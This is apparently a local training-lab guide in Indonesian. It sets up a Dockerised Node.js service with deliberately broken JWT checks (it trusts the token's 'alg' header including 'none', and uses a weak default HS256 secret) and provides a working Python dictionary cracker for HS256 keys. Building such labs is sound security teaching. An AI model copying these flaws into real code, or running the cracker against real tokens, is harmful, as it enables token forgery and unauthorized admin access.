# Lab jwtlab + pembersihan

Meniru dua pola nyata: middleware yang mengambil `alg` dari header token (jalur `none`) dan kunci HS256
lemah dari `.env` (jalur brute + tandatangani ulang). Port `8884`.

```bash
mkdir -p ~/.hermes/labs/jwt-lab
cd ~/.hermes/labs/jwt-lab
cat > package.json <<'JSON'
{ "name": "jwt-lab", "private": true, "dependencies": { "jsonwebtoken": "^9.0.2" } }
JSON
cat > app.js <<'JS'
const http = require('http'); const jwt = require('jsonwebtoken');
const SECRET = process.env.JWT_SECRET || 'secret123'; const FLAG = 'FLAG{jwt_lab_admin_ok}';
function body(req){return new Promise(r=>{let d='';req.on('data',c=>d+=c);req.on('end',()=>{try{r(JSON.parse(d||'{}'))}catch{r({})}})})}
const bearer = req => (req.headers.authorization||'').replace(/^Bearer\s+/i,'');
function loose(req){ const t=bearer(req); if(!t) return null; const d=jwt.decode(t,{complete:true}); if(!d) return null;
  if(d.header.alg==='none') return d.payload;
  try{ return jwt.verify(t,SECRET,{algorithms:[d.header.alg]});}catch{ return null; } }
function strict(req){ try{ return jwt.verify(bearer(req),SECRET,{algorithms:['HS256']});}catch{ return null; } }
http.createServer(async (req,res)=>{
  const u=new URL(req.url,'http://x'); const send=(c,o)=>{res.writeHead(c,{'content-type':'application/json'});res.end(JSON.stringify(o))};
  if(req.method==='POST'&&u.pathname==='/login'){ const b=await body(req); return send(200,{token:jwt.sign({sub:b.user||'budi',role:'user'},SECRET,{algorithm:'HS256',expiresIn:'1h'})}); }
  if(u.pathname==='/health') return send(200,{ok:true,secret_len:SECRET.length});
  if(u.pathname==='/me'){ const p=strict(req); return p?send(200,{payload:p}):send(401,{error:'unauthorized'}); }
  if(u.pathname==='/admin/panel'){ const p=loose(req); return p?send(200,{msg:'panel admin',user:p.sub,role:p.role,flag:'FLAG{panel_terbuka}'}):send(401,{error:'unauthorized'}); }
  if(u.pathname==='/admin/flag'){ const p=strict(req); if(!p) return send(401,{error:'unauthorized'});
    return p.role!=='admin'?send(403,{error:'bukan admin',role:p.role}):send(200,{msg:'rahasia admin',flag:FLAG}); }
  send(404,{error:'not found'});
}).listen(3000,()=>console.log('lab up :3000'));
JS
docker run -d --name jwtlab -p 8884:3000 -v ~/.hermes/labs/jwt-lab:/app -w /app node:20-alpine \
  sh -c "npm install --omit=dev >/tmp/npm.log 2>&1 && node app.js"
sleep 20; curl -s http://127.0.0.1:8884/health
```

`brute.py` (kamus kecil, pengganti `hashcat -m 16500`):

```python
#!/usr/bin/env python3
import base64, hashlib, hmac, json, sys
KAMUS = """secret secret123 secret1 secretkey secret_key jwt jwtsecret jwt_secret jwt123
password password123 passw0rd admin admin123 root toor 123456 12345678 qwerty qwerty123
abc123 letmein changeme change_me default super_secret supersecret mysecret my_secret
s3cr3t s3cret key keys token tokens api api_key apikey jwtkey jwt_key jwt-key
jsonwebtoken node nodejs express dev development staging production test testing
contoh rahasia rahasia123 kunci kuncirahasia budi indonesia bandung jakarta
company corp hs256 topsecret top_secret private""".split()
d = lambda s: base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))
h, p, s = sys.argv[1].split(".")
head = json.loads(d(h))
if head.get("alg") != "HS256": sys.exit("bukan HS256")
pesan, target = (h + "." + p).encode(), d(s)
for i, k in enumerate(KAMUS, 1):
    if hmac.compare_digest(hmac.new(k.encode(), pesan, hashlib.sha256).digest(), target):
        print(f"COCOK setelah {i} percobaan: {k!r}"); break
else:
    print(f"tidak ada di kamus ({len(KAMUS)} kata)")
```

Bersihkan: `docker rm -f jwtlab`.
